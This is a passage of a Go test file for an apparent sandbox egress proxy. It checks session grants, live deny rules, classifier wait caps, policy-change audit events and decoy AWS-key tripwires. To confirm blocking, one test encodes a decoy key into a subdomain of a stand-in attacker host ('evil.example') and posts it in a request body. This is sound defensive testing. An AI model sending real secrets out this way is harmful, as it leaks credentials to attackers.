		client, server := net.Pipe()
		done := make(chan struct{})
		go func() {
			defer close(done)
			srv.HandleTransparent(context.Background(), server, "sts.amazonaws.com", 80)
		}()
		defer func() {
			_ = client.Close()
			<-done
		}()

		br := bufio.NewReader(client)
		send := func(path string) int {
			_ = client.SetDeadline(time.Now().Add(3 * time.Second))
			if _, err := io.WriteString(client, "GET "+path+" HTTP/1.1\r\nHost: sts.amazonaws.com\r\n\r\n"); err != nil {
				t.Fatalf("write %s: %v", path, err)
			}
			resp, err := http.ReadResponse(br, &http.Request{Method: http.MethodGet})
			if err != nil {
				t.Fatalf("read %s: %v", path, err)
			}
			_, _ = io.Copy(io.Discard, resp.Body)
			_ = resp.Body.Close()
			return resp.StatusCode
		}

		// Request 1 triggers classifier once and installs a session grant.
		if st := send("/first"); st != http.StatusOK {
			t.Fatalf("first status = %d, want 200", st)
		}
		if got := judge.calls.Load(); got != 1 {
			t.Fatalf("judge calls after 1st req = %d, want 1", got)
		}
		// Request 2 on the same keep-alive connection uses the session grant.
		if st := send("/second"); st != http.StatusOK {
			t.Fatalf("second status = %d, want 200", st)
		}
		if got := judge.calls.Load(); got != 1 {
			t.Fatalf("judge calls after 2nd req = %d, want 1 (must not re-classify)", got)
		}
		// Live deny stops Request 3 on the same connection without re-classifying.
		if err := eng.Deny("sts.amazonaws.com:80"); err != nil {
			t.Fatalf("Deny: %v", err)
		}
		if st := send("/third"); st != http.StatusForbidden {
			t.Fatalf("third status after live deny = %d, want 403", st)
		}
		if got := judge.calls.Load(); got != 1 {
			t.Fatalf("judge calls after live deny = %d, want 1", got)
		}
	})

	t.Run("transparent decoy classify honors transparent wait cap", func(t *testing.T) {
		rdapOff := false
		eng, err := NewEngine(Config{
			Session: "s-decoy-trans-cap",
			Sandbox: SandboxConfig{Preset: PresetLocked},
			Network: NetworkConfig{Unknown: UnknownClassify, Hold: "5s", AskOpen: "5m"},
			Classifier: api.ClassifierConfig{
				Judge: api.ClassifierJudgeCommand, Command: "true",
				MaxScope: api.ClassifierScopeOnce, Unsure: api.ClassifierUnsureAsk,
				RDAP: &rdapOff,
			},
		})
		if err != nil {
			t.Fatalf("NewEngine: %v", err)
		}
		judgeRelease := make(chan struct{})
		defer close(judgeRelease)
		judge := &countingDecoyJudge{
			fn: func(ctx context.Context, _ classify.JudgeRequest) (classify.JudgeAnswer, error) {
				select {
				case <-judgeRelease:
				case <-ctx.Done():
					return classify.JudgeAnswer{}, ctx.Err()
				}
				return classify.JudgeAnswer{Decision: classify.DecisionUnsure}, nil
			},
		}
		srv, err := NewServer(ServerOptions{
			Engine:               eng,
			Judge:                judge,
			TransparentJudgeWait: 60 * time.Millisecond,
		})
		if err != nil {
			t.Fatalf("NewServer: %v", err)
		}
		t.Cleanup(srv.Close)
		srv.Decoys.Register([]DecoyTripwire{{Name: "aws", Values: []string{"AKIA1234567890ABCDEF"}, Hosts: []string{"sts.amazonaws.com"}}})
		eng.RegisterDecoyHosts(srv.Decoys.Hosts())

		client, server := net.Pipe()
		done := make(chan struct{})
		go func() {
			defer close(done)
			srv.HandleTransparent(context.Background(), server, "sts.amazonaws.com", 80)
		}()
		defer func() {
			_ = client.Close()
			<-done
		}()

		start := time.Now()
		_ = client.SetDeadline(time.Now().Add(3 * time.Second))
		if _, err := io.WriteString(client, "GET /slow HTTP/1.1\r\nHost: sts.amazonaws.com\r\nConnection: close\r\n\r\n"); err != nil {
			t.Fatalf("write: %v", err)
		}
		resp, err := http.ReadResponse(bufio.NewReader(client), &http.Request{Method: http.MethodGet})
		if err != nil {
			t.Fatalf("read: %v", err)
		}
		_, _ = io.Copy(io.Discard, resp.Body)
		_ = resp.Body.Close()
		elapsed := time.Since(start)
		if resp.StatusCode != http.StatusForbidden {
			t.Fatalf("status = %d, want 403", resp.StatusCode)
		}
		if elapsed > time.Second {
			t.Fatalf("transparent decoy classify took %v, expected <= 1s (60ms transparent wait cap)", elapsed)
		}
		if snap := srv.Holds.Snapshot(); len(snap.Held) != 1 || snap.Held[0].Host != "sts.amazonaws.com" {
			t.Fatalf("expected 1 open hold for sts.amazonaws.com after transparent wait cap, got %+v", snap.Held)
		}
	})
}

func TestRegisterFlowRejectionWrites403AndAuditsPolicyChanged(t *testing.T) {
	t.Run("intercepted HTTP/1 request gets 403 and audit on policy change", func(t *testing.T) {
		eng, err := NewEngine(Config{
			Session: "s-reg-intercept",
			Sandbox: SandboxConfig{Preset: PresetLocked},
			Network: NetworkConfig{
				Allow:   []string{"GET race.example/*"},
				Unknown: UnknownDeny,
			},
		})
		if err != nil {
			t.Fatalf("NewEngine: %v", err)
		}
		ap, err := NewAddressPolicyWithHosts(nil)
		if err != nil {
			t.Fatalf("NewAddressPolicyWithHosts: %v", err)
		}
		var once sync.Once
		sd := &SafeDialer{
			Addrs:  ap,
			Engine: eng,
			Resolver: ctxHookResolver{fn: func(_ context.Context, _ string) ([]netip.Addr, error) {
				// Trigger policy deny between decideInterceptRequest and registerFlow.
				once.Do(func() { _ = eng.Deny("race.example") })
				return []netip.Addr{netip.MustParseAddr("93.184.216.34")}, nil
			}},
		}
		var (
			auditMu sync.Mutex
			events  []AuditEvent
		)
		srv, err := NewServer(ServerOptions{
			Engine: eng,
			Addrs:  ap,
			Dialer: sd,
			Audit: func(ev AuditEvent) {
				auditMu.Lock()
				events = append(events, ev)
				auditMu.Unlock()
			},
		})
		if err != nil {
			t.Fatalf("NewServer: %v", err)
		}
		defer srv.Close()

		c1, c2 := net.Pipe()
		done := make(chan struct{})
		go func() {
			defer close(done)
			srv.serveInterceptHTTPConn(context.Background(), c2, interceptConnConfig{
				host:        "race.example",
				port:        443,
				idleTimeout: 5 * time.Second,
				handle: func(w http.ResponseWriter, r *http.Request, _ context.CancelFunc) {
					srv.serveInterceptedRequest(w, r, interceptTarget{host: "race.example", port: 443}, nil, c2)
				},
			})
		}()
		defer func() {
			_ = c1.Close()
			<-done
		}()

		_ = c1.SetDeadline(time.Now().Add(3 * time.Second))
		if _, err := io.WriteString(c1, "GET /item HTTP/1.1\r\nHost: race.example\r\nConnection: close\r\n\r\n"); err != nil {
			t.Fatalf("write: %v", err)
		}
		resp, err := http.ReadResponse(bufio.NewReader(c1), &http.Request{Method: http.MethodGet})
		if err != nil {
			t.Fatalf("expected 403 HTTP response, got read error: %v", err)
		}
		body, _ := io.ReadAll(resp.Body)
		_ = resp.Body.Close()
		if resp.StatusCode != http.StatusForbidden || !strings.Contains(string(body), "Try:") {
			t.Fatalf("response = %d %q, want 403 with Try: hint", resp.StatusCode, string(body))
		}
		auditMu.Lock()
		evs := append([]AuditEvent(nil), events...)
		auditMu.Unlock()
		found := false
		for _, ev := range evs {
			if ev.Rule == "policy_changed" && ev.Decision == string(ActionDeny) && ev.Status == http.StatusForbidden {
				found = true
			}
		}
		if !found {
			t.Fatalf("missing policy_changed audit event: %+v", evs)
		}
	})

	t.Run("deferred decoy HTTP/1 request gets 403 and audit on policy change", func(t *testing.T) {
		eng, err := NewEngine(Config{
			Session: "s-reg-decoy",
			Sandbox: SandboxConfig{Preset: PresetLocked},
			Network: NetworkConfig{
				Allow:   []string{"sts.amazonaws.com:80"},
				Unknown: UnknownDeny,
			},
		})
		if err != nil {
			t.Fatalf("NewEngine: %v", err)
		}
		ap, err := NewAddressPolicyWithHosts(nil)
		if err != nil {
			t.Fatalf("NewAddressPolicyWithHosts: %v", err)
		}
		var once sync.Once
		sd := &SafeDialer{
			Addrs:  ap,
			Engine: eng,
			Resolver: ctxHookResolver{fn: func(_ context.Context, _ string) ([]netip.Addr, error) {
				// Trigger policy deny inside forwardDeferredDecoyRequest before registerConn.
				once.Do(func() { _ = eng.Deny("sts.amazonaws.com") })
				return []netip.Addr{netip.MustParseAddr("93.184.216.34")}, nil
			}},
		}
		var (
			auditMu sync.Mutex
			events  []AuditEvent
		)
		srv, err := NewServer(ServerOptions{
			Engine: eng,
			Addrs:  ap,
			Dialer: sd,
			Audit: func(ev AuditEvent) {
				auditMu.Lock()
				events = append(events, ev)
				auditMu.Unlock()
			},
		})
		if err != nil {
			t.Fatalf("NewServer: %v", err)
		}
		defer srv.Close()
		srv.Decoys.Register([]DecoyTripwire{{Name: "aws", Values: []string{"AKIA1234567890ABCDEF"}, Hosts: []string{"sts.amazonaws.com"}}})
		eng.RegisterDecoyHosts(srv.Decoys.Hosts())

		client, server := net.Pipe()
		done := make(chan struct{})
		go func() {
			defer close(done)
			srv.serveDeniedDecoyHTTPConn(context.Background(), server, "http", "sts.amazonaws.com", 80, Decision{Action: ActionAllow, Rule: "allow:sts.amazonaws.com:80"}, http.MethodGet, true)
		}()
		defer func() {
			_ = client.Close()
			<-done
		}()

		_ = client.SetDeadline(time.Now().Add(3 * time.Second))
		if _, err := io.WriteString(client, "GET /item HTTP/1.1\r\nHost: sts.amazonaws.com\r\nConnection: close\r\n\r\n"); err != nil {
			t.Fatalf("write: %v", err)
		}
		resp, err := http.ReadResponse(bufio.NewReader(client), &http.Request{Method: http.MethodGet})
		if err != nil {
			t.Fatalf("expected 403 HTTP response, got read error: %v", err)
		}
		body, _ := io.ReadAll(resp.Body)
		_ = resp.Body.Close()
		if resp.StatusCode != http.StatusForbidden || !strings.Contains(string(body), "Try:") {
			t.Fatalf("response = %d %q, want 403 with Try: hint", resp.StatusCode, string(body))
		}
		auditMu.Lock()
		evs := append([]AuditEvent(nil), events...)
		auditMu.Unlock()
		found := false
		for _, ev := range evs {
			if ev.Rule == "policy_changed" && ev.Decision == string(ActionDeny) && ev.Status == http.StatusForbidden {
				found = true
			}
		}
		if !found {
			t.Fatalf("missing policy_changed audit event: %+v", evs)
		}
	})
}

func TestDecoyRefusalsIncludeTryHintAndKeepAuditWhy(t *testing.T) {
	eng, err := NewEngine(Config{
		Session: "s-decoy-try",
		Sandbox: SandboxConfig{Preset: PresetLocked},
	})
	if err != nil {
		t.Fatal(err)
	}
	ap, err := NewAddressPolicyWithHosts(nil)
	if err != nil {
		t.Fatal(err)
	}
	var (
		auditMu sync.Mutex
		events  []AuditEvent
	)
	const decoyKey = "FAKEAWSDECOYTESTVALUE"
	decoys := NewDecoyRegistry()
	decoys.Register([]DecoyTripwire{{Name: "aws", Values: []string{decoyKey}, Hosts: []string{"sts.amazonaws.com"}}})
	srv, err := NewServer(ServerOptions{
		Engine: eng,
		Addrs:  ap,
		Dialer: NewSafeDialer(ap, eng),
		Decoys: decoys,
		Audit: func(ev AuditEvent) {
			auditMu.Lock()
			events = append(events, ev)
			auditMu.Unlock()
		},
	})
	if err != nil {
		t.Fatal(err)
	}
	defer srv.Close()

	// 1. Host check refusal includes Try: hint while audit Why stays concise.
	hostMsg, hit := srv.checkDecoyHost(decoyKey+".evil.example", 443, string(ModeSplice), http.MethodConnect)
	if !hit || !strings.Contains(hostMsg, "decoy aws") || !strings.Contains(hostMsg, "Try:") {
		t.Fatalf("checkDecoyHost = (%q, %v), want decoy aws + Try: hint", hostMsg, hit)
	}

	// 2. Request check refusal includes Try: hint while audit Why stays concise.
	req := httptest.NewRequest(http.MethodPost, "https://sts.amazonaws.com/v1", strings.NewReader("key="+decoyKey))
	status, reqMsg, hit := srv.checkRequestDecoy(req, "sts.amazonaws.com", 443, string(ModeIntercept), http.MethodPost, "/v1", true)
	if !hit || status != http.StatusForbidden || !strings.Contains(reqMsg, "decoy aws") || !strings.Contains(reqMsg, "Try:") {
		t.Fatalf("checkRequestDecoy = (%d, %q, %v), want 403 + decoy aws + Try: hint", status, reqMsg, hit)
	}

	// 3. Gateway check refusal includes Try: hint while audit Why stays concise.
	rec := httptest.NewRecorder()
	gwReq := httptest.NewRequest(http.MethodPost, "http://127.0.0.1:3128/gw/anthropic/v1/messages", nil)
	route := &gatewayRoute{slug: "anthropic", upstreamHost: "api.anthropic.com", upstreamPort: 443}
	if !srv.Gateway.checkGatewayDecoy(rec, gwReq, route, "/v1/messages", []byte(decoyKey)) {
		t.Fatal("checkGatewayDecoy did not block decoy body")
	}
	if rec.Code != http.StatusForbidden || !strings.Contains(rec.Body.String(), "decoy aws") || !strings.Contains(rec.Body.String(), "Try:") {
		t.Fatalf("checkGatewayDecoy response = %d %q, want 403 + decoy aws + Try: hint", rec.Code, rec.Body.String())
	}

	auditMu.Lock()
	defer auditMu.Unlock()
	if len(events) != 3 {
		t.Fatalf("audit events = %d, want 3: %+v", len(events), events)
	}
	for i, ev := range events {
		if strings.Contains(ev.Why, "Try:") || !strings.HasPrefix(ev.Why, "decoy aws, sent to ") {
			t.Fatalf("audit[%d].Why = %q, want concise audit reason without Try: hint", i, ev.Why)
		}
	}
}
